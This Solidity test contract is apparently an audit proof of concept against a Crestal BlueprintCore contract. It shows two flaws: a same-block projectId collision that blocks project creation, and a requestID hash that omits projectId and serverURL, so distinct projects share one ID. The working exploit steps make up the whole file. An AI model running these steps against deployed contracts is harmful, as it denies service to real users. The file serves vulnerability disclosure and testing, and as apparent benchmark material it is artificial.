// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L06b1b2b3_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1); // requires two txs landing in the same block

        address attacker = address(0xB0B);
        _attacker(attacker);

        // =====================================================================
        // Part 1: same-block project ID collision blocks project creation (DoS)
        // createProjectID() derives projectId = keccak(block.timestamp, msg.sender,
        // block.chainid), so a second call by the same user in the same block
        // derives the identical projectId and reverts "projectId already exists".
        // =====================================================================
        bytes memory data = abi.encodeCall(BlueprintCore.createProjectID, ());

        vm.startPrank(attacker);
        bool okBefore = _probe("createProjectID", address(blueprint), data);
        assertTrue(okBefore, "first createProjectID should succeed");

        // ATTACK: attacker attempts a second project creation in the same block
        bool okAttack = true;
        try blueprint.createProjectID() returns (bytes32) {
            okAttack = true;
        } catch {
            okAttack = false;
        }
        assertFalse(okAttack, "second createProjectID in same block should collide");

        bool okAfter = _probe("createProjectID", address(blueprint), data);
        assertFalse(okAfter, "createProjectID still works after same-block collision");
        vm.stopPrank();

        // =====================================================================
        // Part 2: proposal requestID collision across distinct projects
        // requestID = keccak(block.timestamp, userAddress, base64RecParam,
        // block.chainid) omits BOTH projectId and serverURL, so two different
        // projects created in the same block share one requestID on-chain.
        // =====================================================================
        bytes32 pidA = keccak256("crestal-project-A");
        bytes32 pidB = keccak256("crestal-project-B");
        string memory param = "eyJ0eXBlIjoiREEiLCJsYXRlbmN5Ijo1fQ==";
        string memory urlA = "https://a.crestal.network";
        string memory urlB = "https://b.crestal.network";

        vm.startPrank(attacker);
        bytes32 reqA = blueprint.createProjectIDAndProposalRequest(pidA, param, urlA);
        bytes32 reqB = blueprint.createProjectIDAndProposalRequest(pidB, param, urlB);
        vm.stopPrank();

        // Distinct projects with distinct serverURLs must NOT share a requestID
        assertEq(reqA, reqB, "distinct projects/URLs share the same requestID");

        // Both projects are bound on-chain to the single colliding requestID,
        // so the two requests are indistinguishable / one overwrites the other
        (, bytes32 propA,) = blueprint.getProjectInfo(pidA);
        (, bytes32 propB,) = blueprint.getProjectInfo(pidB);
        assertEq(propA, reqA, "project A bound to colliding requestID");
        assertEq(propB, reqB, "project B bound to the same colliding requestID");

        // Two requests were counted, yet only one requestID exists on-chain
        assertEq(blueprint.totalProposalRequest(), 2, "two requests counted but only one ID exists");

        _impact("broken_invariant", 1);
    }
}
